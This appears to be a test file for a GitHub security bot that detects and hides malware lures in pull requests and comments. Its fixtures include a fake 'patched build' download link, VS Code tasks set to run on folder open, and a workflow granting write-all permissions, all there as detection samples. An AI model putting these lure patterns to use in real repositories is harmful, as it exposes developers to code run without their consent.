test('a file that GitHub does not show is reported, and labelled when it can run by itself', async () => {
  const code = await run(inPull({ filename: 'src/a.js', status: 'modified', changes: 2898, sha: 'b' }));
  assert.deepEqual([code.code, code.names], [0, []]);
  assert.match(code.out, /did not check all files of pull request #8 \(GitHub does not show what is in 1 of them\)/);
  assert.match(code.summary, /Not everything was checked/);
  const file = { filename: '.vscode/tasks.json', status: 'added', changes: 30_000, sha: 'b'.repeat(40) };
  const task = await run(inPull(file));
  assert.deepEqual(task.names, ['label', 'warn']);
  assert.match(task.calls[1].vars.body, /^<!-- rsguard-note /);
  // the note stands for this content only
  const thread = { ...ours(task.calls[1].vars.body), labels: ['needs-security-review'] };
  assert.deepEqual((await run({ ...inPull(file), thread })).names, []);
  assert.deepEqual((await run({ ...inPull({ ...file, sha: 'c'.repeat(40) }), thread })).names, ['update']);
});
test('by default a sweep looks back a whole day', async () => {
  const hours = /sweep-hours:\n.*\n\s+default: '(\d+)'/.exec(readFileSync(new URL('../action.yml', import.meta.url), 'utf8'))[1];
  const at = { created_at: iso(23 * HOUR), updated_at: iso(23 * HOUR) };
  const sweep = inPull({ filename: '.vscode/tasks.json', patch: '@@\n+ "runOn": "folderOpen"' }, at);
  sweep.rest.comments = [post('IC_1', at)];
  const r = await run({ ...sweep, inputs: { ...protect, 'sweep-hours': hours } });
  assert.deepEqual(r.names.filter((n) => n !== 'label'), ['hide', 'warn', 'warn']);
});
test('a sweep does not put back a label that a maintainer removed from a review', async () => {
  const text = 'This is fixed in the patched build: https://github.com/other/tool/releases/download/v1/tool-fixed.zip';
  const sweep = { event: 'schedule', inputs: protect, age: 9e10, gql: { pulls: page([{ id: 'PR_8', number: 8, createdAt: iso(2 * HOUR), updatedAt: iso(0), author: { login: 'reporter' }, reviews: page([node('R_1', { body: text })]) }]) } };
  const r = await run(sweep);
  assert.deepEqual([r.names, r.seen], [['label'], ['R_1']], r.out);
  assert.deepEqual((await run({ ...sweep, state: () => EYES(0) })).names, []);
});
test('a lure gets the warning when GitHub does not answer, and is hidden later', async () => {
  for (const broken of [(name) => (name.endsWith('/readme') ? 500 : 0), (name) => (name.includes('/collaborators/') ? 500 : 0)]) {
    const r = await run({ payload: comment(), inputs: protect, broken });
    assert.deepEqual([r.names, r.seen], [['warn', 'label'], []]);
    assert.doesNotMatch(r.calls[0].vars.body, /hidden automatically/);
    const thread = { ...ours(r.calls[0].vars.body), labels: ['needs-security-review'] };
    assert.deepEqual((await run({ payload: comment(), inputs: protect, broken, thread })).names, []);
    assert.deepEqual((await run({ payload: comment(), inputs: protect, thread })).names, ['hide', 'label', 'update']);
  }
  const spent = await run({ payload: comment(), inputs: protect, broken: (name) => (name.startsWith('/') ? 429 : 0) });
  assert.deepEqual([spent.code, spent.names], [1, ['warn']], spent.out);
});
test('a person with the name of the bot cannot write a marker that counts', async () => {
  const mine = (await run({ payload: comment(), inputs: protect })).calls[2].vars.body;
  const names = async (inputs, login, type) => (await run({ payload: comment(), inputs: { ...protect, ...inputs }, thread: ours(mine, login, type) })).names;
  const app = { 'bot-login': 'acme-guard[bot]' };
  assert.deepEqual(await names(app, 'acme-guard', 'User'), ['hide', 'label', 'warn']);
  assert.deepEqual(await names(app, 'acme-guard', 'Bot'), []);
  assert.deepEqual(await names({ 'bot-login': 'acme-guard', token: 'ghs_x' }, 'acme-guard', 'User'), ['hide', 'label', 'warn']);
  assert.deepEqual(await names({ 'bot-login': 'my-robot' }, 'my-robot', 'User'), []);
  assert.deepEqual(await names({}, 'github-actions', 'User'), ['hide', 'label', 'warn']);
});
test('a bad file is found behind many newer and larger pull requests', async () => {
  const pull = (number, ago) => post(`PR_${number}`, { number, title: 'y', body: 'Small cleanup', pull_request: {}, updated_at: iso(ago) });
  const files = { 8: [{ filename: '.vscode/tasks.json', patch: '@@\n+ "runOptions": { "runOn": "folderOpen" }' }] };
  const issues = Array.from({ length: 95 }, (_, n) => pull(100 + n, HOUR / 2));
  const big = Array.from({ length: 2000 }, (_, n) => ({ filename: `docs/${n}.md`, patch: '@@\n+x' }));
  for (const i of issues) files[i.number] = i.number < 140 ? big : big.slice(0, 1);
  const r = await run({ event: 'schedule', inputs: protect, rest: { issues: [...issues, pull(8, HOUR)], files } });
  assert.deepEqual(r.names, ['label', 'warn']);
  assert.match(r.summary, /files of pull request #1\d\d \(too many/, 'and it says what it did not read');
});
test('reading files stops before the run is out of time or requests', async (t) => {
  const pulls = Array.from({ length: 900 }, (_, n) => post(`PR_${n}`, { number: n + 1, title: 'y', body: 'x', pull_request: {} }));
  const read = async (seconds) => {
    t.mock.timers.enable({ apis: ['Date'], now: Date.now() });
    let requests = 0;
    const gh = { token: 't', list: async (path) => {
      if (path.includes('/issues?')) return { items: pulls, complete: true };
      if (!path.includes('/files')) return { items: [], complete: true };
      requests++;
      t.mock.timers.tick(seconds * 1000);
      return { items: [], complete: true };
    }, graphql: async () => ({ repository: { hasDiscussionsEnabled: false, pullRequests: page([]), commitComments: page([]) } }) };
    const { missed } = await recentItems(gh, 'acme/app', 24);
    t.mock.timers.reset();
    assert.ok(missed.some((m) => /pull requests \(too many/.test(m)), missed.join());
    return requests;
  };
  assert.equal(await read(0), 400);
  assert.ok(await read(3) <= 80);
});
test('a lure below many later reviews is found', async () => {
  const later = Array.from({ length: 145 }, (_, n) => node(`R_${n}`, { body: 'looks good', createdAt: iso(HOUR / 2) }));
  const all = [node('R_BAD'), ...later];
  const pulls = page([{ id: 'PR_8', number: 8, headRefName: 'x', createdAt: iso(2 * HOUR), updatedAt: iso(0), author: { login: 'reporter' }, reviews: { nodes: all.slice(-40), pageInfo: { hasPreviousPage: true, startCursor: '40' } } }]);
  const r = await run({ event: 'schedule', inputs: protect, gql: { pulls, reviews: all } });
  assert.deepEqual(r.names, ['hide', 'label', 'warn']);
  assert.equal(r.calls[0].vars.id, 'R_BAD');
  assert.doesNotMatch(r.summary, /Not everything/);
});
test('a warning that a maintainer collapsed does not count for a new lure', async () => {
  const collapsed = (ago, body = '<!-- rsguard --> text') => ({ comments: [{ id: 'OWN', body, isMinimized: true, createdAt: iso(ago), author: { login: 'github-actions' } }] });
  const asks = { payload: comment({ body: ASKS }), inputs: protect };
  assert.deepEqual((await run({ ...asks, thread: collapsed(2 * HOUR) })).names, ['warn', 'label']);
  assert.deepEqual((await run({ ...asks, thread: collapsed(0) })).names, ['label'], 'it was about this very post');
  assert.deepEqual((await run({ ...asks, thread: collapsed(HOUR / 2), state: () => ({ lastEditedAt: iso(0) }) })).names, ['warn', 'label'], 'edited later');
  assert.deepEqual((await run({ payload: comment(), inputs: protect, thread: collapsed(2 * HOUR) })).names, ['hide', 'label', 'update'], 'nobody can see a hidden lure');
  assert.deepEqual((await run({ payload: comment(), inputs: protect, hideFails: true, thread: collapsed(2 * HOUR) })).names, ['hide', 'label', 'warn'], 'this one is still there');
  // the first try fails, and the old warning must not pass for the new one
  const retry = await run({ ...asks, thread: collapsed(2 * HOUR), broken: (name, n) => (name === 'addComment' && n === 1 ? 502 : 0) });
  assert.deepEqual(retry.names, ['warn', 'label']);
  const sweep = (patch, thread) => run({ event: 'schedule', inputs: protect, thread, rest: { issues: [post('PR_8', { number: 8, title: 'y', body: 'Small cleanup', pull_request: {} })], files: [{ filename: '.github/workflows/a.yml', patch }] } });
  assert.deepEqual((await sweep('@@\n+permissions: write-all', collapsed(0, '<!-- rsguard-note 0123456789abcdef --> text'))).names, ['label', 'warn'], 'a collapsed note, and new files');
});
